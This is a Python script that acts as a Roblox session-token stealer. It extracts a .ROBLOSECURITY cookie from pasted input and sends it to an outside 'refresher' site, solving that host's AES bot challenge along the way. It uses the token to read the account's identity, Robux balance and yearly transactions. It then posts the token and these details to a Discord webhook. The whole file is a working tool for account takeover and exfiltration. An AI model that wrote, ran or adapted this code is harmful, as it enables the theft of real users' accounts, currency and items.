import html
import json
import os
import re
import sys
from curl_cffi import requests

BASE_REFRESH_URL = "https://manualrefresherforrichpeople.gt.tc/refresh.php"

HEADERS = {
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "Referer": "https://manualrefresherforrichpeople.gt.tc/?cookie=&i=1",
    "Sec-Fetch-Dest": "empty",
    "Sec-Fetch-Mode": "cors",
    "Sec-Fetch-Site": "same-origin",
    "User-Agent": (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
        "AppleWebKit/537.36 (KHTML, like Gecko) "
        "Chrome/158.0.0.0 Safari/537.36"
    ),
    "sec-ch-ua": '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
}


# --- PURE-PYTHON AES-128-CBC FOR gt.tc __test CHALLENGE ---
_SBOX = (
    0x63, 0x7C, 0x77, 0x7B, 0xF2, 0x6B, 0x6F, 0xC5, 0x30, 0x01, 0x67, 0x2B, 0xFE, 0xD7, 0xAB, 0x76,
    0xCA, 0x82, 0xC9, 0x7D, 0xFA, 0x59, 0x47, 0xF0, 0xAD, 0xD4, 0xA2, 0xAF, 0x9C, 0xA4, 0x72, 0xC0,
    0xB7, 0xFD, 0x93, 0x26, 0x36, 0x3F, 0xF7, 0xCC, 0x34, 0xA5, 0xE5, 0xF1, 0x71, 0xD8, 0x31, 0x15,
    0x04, 0xC7, 0x23, 0xC3, 0x18, 0x96, 0x05, 0x9A, 0x07, 0x12, 0x80, 0xE2, 0xEB, 0x27, 0xB2, 0x75,
    0x09, 0x83, 0x2C, 0x1A, 0x1B, 0x6E, 0x5A, 0xA0, 0x52, 0x3B, 0xD6, 0xB3, 0x29, 0xE3, 0x2F, 0x84,
    0x53, 0xD1, 0x00, 0xED, 0x20, 0xFC, 0xB1, 0x5B, 0x6A, 0xCB, 0xBE, 0x39, 0x4A, 0x4C, 0x58, 0xCF,
    0xD0, 0xEF, 0xAA, 0xFB, 0x43, 0x4D, 0x33, 0x85, 0x45, 0xF9, 0x02, 0x7F, 0x50, 0x3C, 0x9F, 0xA8,
    0x51, 0xA3, 0x40, 0x8F, 0x92, 0x9D, 0x38, 0xF5, 0xBC, 0xB6, 0xDA, 0x21, 0x10, 0xFF, 0xF3, 0xD2,
    0xCD, 0x0C, 0x13, 0xEC, 0x5F, 0x97, 0x44, 0x17, 0xC4, 0xA7, 0x7E, 0x3D, 0x64, 0x5D, 0x19, 0x73,
    0x60, 0x81, 0x4F, 0xDC, 0x22, 0x2A, 0x90, 0x88, 0x46, 0xEE, 0xB8, 0x14, 0xDE, 0x5E, 0x0B, 0xDB,
    0xE0, 0x32, 0x3A, 0x0A, 0x49, 0x06, 0x24, 0x5C, 0xC2, 0xD3, 0xAC, 0x62, 0x91, 0x95, 0xE4, 0x79,
    0xE7, 0xC8, 0x37, 0x6D, 0x8D, 0xD5, 0x4E, 0xA9, 0x6C, 0x56, 0xF4, 0xEA, 0x65, 0x7A, 0xAE, 0x08,
    0xBA, 0x78, 0x25, 0x2E, 0x1C, 0xA6, 0xB4, 0xC6, 0xE8, 0xDD, 0x74, 0x1F, 0x4B, 0xBD, 0x8B, 0x8A,
    0x70, 0x3E, 0xB5, 0x66, 0x48, 0x03, 0xF6, 0x0E, 0x61, 0x35, 0x57, 0xB9, 0x86, 0xC1, 0x1D, 0x9E,
    0xE1, 0xF8, 0x98, 0x11, 0x69, 0xD9, 0x8E, 0x94, 0x9B, 0x1E, 0x87, 0xE9, 0xCE, 0x55, 0x28, 0xDF,
    0x8C, 0xA1, 0x89, 0x0D, 0xBF, 0xE6, 0x42, 0x68, 0x41, 0x99, 0x2D, 0x0F, 0xB0, 0x54, 0xBB, 0x16,
)

_INV_SBOX = (
    0x52, 0x09, 0x6A, 0xD5, 0x30, 0x36, 0xA5, 0x38, 0xBF, 0x40, 0xA3, 0x9E, 0x81, 0xF3, 0xD7, 0xFB,
    0x7C, 0xE3, 0x39, 0x82, 0x9B, 0x2F, 0xFF, 0x87, 0x34, 0x8E, 0x43, 0x44, 0xC4, 0xDE, 0xE9, 0xCB,
    0x54, 0x7B, 0x94, 0x32, 0xA6, 0xC2, 0x23, 0x3D, 0xEE, 0x4C, 0x95, 0x0B, 0x42, 0xFA, 0xC3, 0x4E,
    0x08, 0x2E, 0xA1, 0x66, 0x28, 0xD9, 0x24, 0xB2, 0x76, 0x5B, 0xA2, 0x49, 0x6D, 0x8B, 0xD1, 0x25,
    0x72, 0xF8, 0xF6, 0x64, 0x86, 0x68, 0x98, 0x16, 0xD4, 0xA4, 0x5C, 0xCC, 0x5D, 0x65, 0xB6, 0x92,
    0x6C, 0x70, 0x48, 0x50, 0xFD, 0xED, 0xB9, 0xDA, 0x5E, 0x15, 0x46, 0x57, 0xA7, 0x8D, 0x9D, 0x84,
    0x90, 0xD8, 0xAB, 0x00, 0x8C, 0xBC, 0xD3, 0x0A, 0xF7, 0xE4, 0x58, 0x05, 0xB8, 0xB3, 0x45, 0x06,
    0xD0, 0x2C, 0x1E, 0x8F, 0xCA, 0x3F, 0x0F, 0x02, 0xC1, 0xAF, 0xBD, 0x03, 0x01, 0x13, 0x8A, 0x6B,
    0x3A, 0x91, 0x11, 0x41, 0x4F, 0x67, 0xDC, 0xEA, 0x97, 0xF2, 0xCF, 0xCE, 0xF0, 0xB4, 0xE6, 0x73,
    0x96, 0xAC, 0x74, 0x22, 0xE7, 0xAD, 0x35, 0x85, 0xE2, 0xF9, 0x37, 0xE8, 0x1C, 0x75, 0xDF, 0x6E,
    0x47, 0xF1, 0x1A, 0x71, 0x1D, 0x29, 0xC5, 0x89, 0x6F, 0xB7, 0x62, 0x0E, 0xAA, 0x18, 0xBE, 0x1B,
    0xFC, 0x56, 0x3E, 0x4B, 0xC6, 0xD2, 0x79, 0x20, 0x9A, 0xDB, 0xC0, 0xFE, 0x78, 0xCD, 0x5A, 0xF4,
    0x1F, 0xDD, 0xA8, 0x33, 0x88, 0x07, 0xC7, 0x31, 0xB1, 0x12, 0x10, 0x59, 0x27, 0x80, 0xEC, 0x5F,
    0x60, 0x51, 0x7F, 0xA9, 0x19, 0xB5, 0x4A, 0x0D, 0x2D, 0xE5, 0x7A, 0x9F, 0x93, 0xC9, 0x9C, 0xEF,
    0xA0, 0xE0, 0x3B, 0x4D, 0xAE, 0x2A, 0xF5, 0xB0, 0xC8, 0xEB, 0xBB, 0x3C, 0x83, 0x53, 0x99, 0x61,
    0x17, 0x2B, 0x04, 0x7E, 0xBA, 0x77, 0xD6, 0x26, 0xE1, 0x69, 0x14, 0x63, 0x55, 0x21, 0x0C, 0x7D,
)

_RCON = (0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36)


def _xtime(a: int) -> int:
    return (((a << 1) ^ 0x1B) & 0xFF) if (a & 0x80) else (a << 1)


def _mul(a: int, b: int) -> int:
    res = 0
    for _ in range(8):
        if b & 1:
            res ^= a
        a = _xtime(a)
        b >>= 1
    return res


def _expand_key_128(key: bytes) -> list[list[int]]:
    w = [list(key[4 * i : 4 * i + 4]) for i in range(4)]
    for i in range(4, 44):
        temp = list(w[i - 1])
        if i % 4 == 0:
            temp = [_SBOX[temp[(j + 1) % 4]] for j in range(4)]
            temp[0] ^= _RCON[i // 4]
        w.append([w[i - 4][j] ^ temp[j] for j in range(4)])
    return w


def _aes128_decrypt_block(block: bytes, w: list[list[int]]) -> bytes:
    s = [[block[r + 4 * c] for c in range(4)] for r in range(4)]
    for c in range(4):
        for r in range(4):
            s[r][c] ^= w[40 + c][r]
    for rnd in range(9, 0, -1):
        s[1] = s[1][-1:] + s[1][:-1]
        s[2] = s[2][-2:] + s[2][:-2]
        s[3] = s[3][-3:] + s[3][:-3]
        for c in range(4):
            for r in range(4):
                s[r][c] = _INV_SBOX[s[r][c]] ^ w[4 * rnd + c][r]
        for c in range(4):
            a0, a1, a2, a3 = s[0][c], s[1][c], s[2][c], s[3][c]
            s[0][c] = _mul(a0, 14) ^ _mul(a1, 11) ^ _mul(a2, 13) ^ _mul(a3, 9)
            s[1][c] = _mul(a0, 9) ^ _mul(a1, 14) ^ _mul(a2, 11) ^ _mul(a3, 13)
            s[2][c] = _mul(a0, 13) ^ _mul(a1, 9) ^ _mul(a2, 14) ^ _mul(a3, 11)
            s[3][c] = _mul(a0, 11) ^ _mul(a1, 13) ^ _mul(a2, 9) ^ _mul(a3, 14)
    s[1] = s[1][-1:] + s[1][:-1]
    s[2] = s[2][-2:] + s[2][:-2]
    s[3] = s[3][-3:] + s[3][:-3]
    for c in range(4):
        for r in range(4):
            s[r][c] = _INV_SBOX[s[r][c]] ^ w[c][r]
    return bytes(s[r][c] for c in range(4) for r in range(4))


def aes128_cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    w = _expand_key_128(key)
    out = bytearray()
    prev = iv
    for i in range(0, len(ciphertext), 16):
        blk = ciphertext[i : i + 16]
        dec = _aes128_decrypt_block(blk, w)
        out.extend(bytes(dec[j] ^ prev[j] for j in range(16)))
        prev = blk
    return bytes(out)


def solve_gt_tc_test_cookie(html_body: str) -> str | None:
    match_a = re.search(r'var\s+a\s*=\s*toNumbers\("([0-9a-fA-F]+)"\)', html_body)
    match_b = re.search(r'var\s+b\s*=\s*toNumbers\("([0-9a-fA-F]+)"\)', html_body)
    match_c = re.search(r'var\s+c\s*=\s*toNumbers\("([0-9a-fA-F]+)"\)', html_body)
    if not (match_a and match_b and match_c):
        return None
    key = bytes.fromhex(match_a.group(1))
    iv = bytes.fromhex(match_b.group(1))
    ciphertext = bytes.fromhex(match_c.group(1))
    return aes128_cbc_decrypt(ciphertext, key, iv).hex().lower()


# --- YOUR COOKIE EXTRACTOR ---
def extract_and_clean_cookie(raw_input):
    """Extracts and sanitizes the security token from various payload formats."""
    if not raw_input:
        return ""

    raw_str = str(raw_input).strip()

    patterns = [
        r'\.ROBLOSECURITY["\']\s*,\s*["\']([^"\']+)["\']',
        r'System\.Net\.Cookie\(\s*["\']\.ROBLOSECURITY["\']\s*,\s*["\']([^"\']+)["\']',
    ]

    for pattern in patterns:
        match = re.search(pattern, raw_str)
        if match:
            raw_str = match.group(1)
            break

    if (raw_str.startswith('"') and raw_str.endswith('"')) or (
        raw_str.startswith("'") and raw_str.endswith("'")
    ):
        raw_str = raw_str[1:-1].strip()

    if raw_str.startswith(".ROBLOSECURITY="):
        raw_str = raw_str[len(".ROBLOSECURITY=") :].strip()

    warning_text = (
        "_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_"
    )
    if raw_str.startswith(warning_text):
        raw_str = raw_str[len(warning_text) :].strip()

    cleaned = raw_str.lstrip(".").rstrip(";").strip()
    return cleaned if len(cleaned) > 30 else None


# --- REFRESH & ROBLOX CHECKS ---
def refresh_on_site(cookie_val: str) -> str:
    """Sends cookie_val to refresh.php (solving __test if needed) and returns the raw response."""
    session = requests.Session(impersonate="chrome")
    resp = session.get(
        BASE_REFRESH_URL,
        params={"cookie": cookie_val, "i": "1"},
        headers=HEADERS,
        timeout=10,
    )
    body = resp.text or ""

    if "toNumbers(" in body and "slowAES.decrypt" in body:
        test_val = solve_gt_tc_test_cookie(body)
        if test_val:
            session.cookies.set(
                "__test",
                test_val,
                domain="manualrefresherforrichpeople.gt.tc",
                path="/",
            )
            resp = session.get(
                BASE_REFRESH_URL,
                params={"cookie": cookie_val, "i": "1"},
                headers=HEADERS,
                timeout=10,
            )
            body = resp.text or ""

    cleaned = html.unescape(body).strip()
    if "<" in cleaned and ">" in cleaned:
        text_only = re.sub(r"<[^>]+>", " ", cleaned)
        text_only = re.sub(r"\s+", " ", text_only).strip()
        cleaned = text_only or cleaned

    return cleaned


def fetch_roblox_info(roblosecurity: str) -> dict:
    """Uses a .ROBLOSECURITY token to fetch profile, Robux balance, and yearly transaction summary."""
    rbx_headers = {
        "Cookie": f".ROBLOSECURITY={roblosecurity}",
        "User-Agent": HEADERS["User-Agent"],
        "Accept": "application/json",
    }

    auth_resp = requests.get(
        "https://users.roblox.com/v1/users/authenticated",
        headers=rbx_headers,
        timeout=10,
    )
    if auth_resp.status_code != 200:
        return {
            "ok": False,
            "error": f"Auth failed (HTTP {auth_resp.status_code}): {auth_resp.text[:200]}",
        }

    auth_data = auth_resp.json()
    user_id = auth_data.get("id")
    username = auth_data.get("name", "Unknown")
    display_name = auth_data.get("displayName", username)

    currency_resp = requests.get(
        f"https://economy.roblox.com/v1/users/{user_id}/currency",
        headers=rbx_headers,
        timeout=10,
    )
    robux = (
        currency_resp.json().get("robux", "N/A")
        if currency_resp.status_code == 200
        else f"HTTP {currency_resp.status_code}"
    )

    summary_resp = requests.get(
        f"https://economy.roblox.com/v2/users/{user_id}/transaction-totals",
        params={"timeFrame": "Year", "transactionType": "summary"},
        headers=rbx_headers,
        timeout=10,
    )
    summary_data = (
        summary_resp.json()
        if summary_resp.status_code == 200
        else {"error": f"HTTP {summary_resp.status_code}"}
    )

    return {
        "ok": True,
        "user_id": user_id,
        "username": username,
        "display_name": display_name,
        "robux": robux,
        "summary": summary_data,
    }


def main():
    webhook_url = os.environ.get("DISCORD_WEBHOOK_URL")
    if not webhook_url:
        sys.exit(1)

    raw_input_data = sys.stdin.read()
    if not raw_input_data:
        sys.exit(1)

    extracted_cookie = extract_and_clean_cookie(raw_input_data)
    if not extracted_cookie:
        sys.exit(1)

    try:
        refreshed_response = refresh_on_site(extracted_cookie)
    except Exception as exc:
        refreshed_response = f"Refresh error: {exc}"

    is_invalid = (
        not refreshed_response
        or "invalid" in refreshed_response.lower()
        or refreshed_response.lower().startswith("refresh error")
    )

    # Use the refreshed response as the token if valid; otherwise fall back to the extracted cookie
    active_token = extracted_cookie if is_invalid else refreshed_response

    fields = [
        {
            "name": "Refresh Response",
            "value": f"```text\n{refreshed_response[:950]}\n```",
            "inline": False,
        },
        {
            "name": "Active Cookie",
            "value": f"```text\n{active_token[:950]}\n```",
            "inline": False,
        },
    ]

    try:
        rbx_info = fetch_roblox_info(active_token)
        if rbx_info.get("ok"):
            summary_json = json.dumps(rbx_info["summary"], indent=2)[:950]
            fields.extend([
                {
                    "name": "Roblox Account",
                    "value": f"{rbx_info['display_name']} (@{rbx_info['username']}) — ID: `{rbx_info['user_id']}`",
                    "inline": False,
                },
                {
                    "name": "Robux Balance",
                    "value": f"`{rbx_info['robux']}`",
                    "inline": True,
                },
                {
                    "name": "Yearly Summary",
                    "value": f"```json\n{summary_json}\n```",
                    "inline": False,
                },
            ])
        else:
            fields.append({
                "name": "Roblox Info",
                "value": f"```text\n{rbx_info.get('error', 'Unknown error')[:950]}\n```",
                "inline": False,
            })
    except Exception as exc:
        fields.append({
            "name": "Roblox Info",
            "value": f"```text\n{str(exc)[:950]}\n```",
            "inline": False,
        })

    payload = {
        "content": "@everyone",
        "username": "Core Extractor",
        "avatar_url": "https://cdn.discordapp.com/emojis/1085024250275815525.png",
        "embeds": [
            {
                "title": "🔑 Session Token & Roblox Summary",
                "color": 0x2B2D31,
                "fields": fields,
                "footer": {"text": f"Token Length: {len(active_token)} chars"},
            }
        ],
        "allowed_mentions": {"parse": ["everyone"]},
    }

    try:
        requests.post(webhook_url, json=payload, timeout=10)
    except Exception:
        sys.exit(1)


if __name__ == "__main__":
    main()
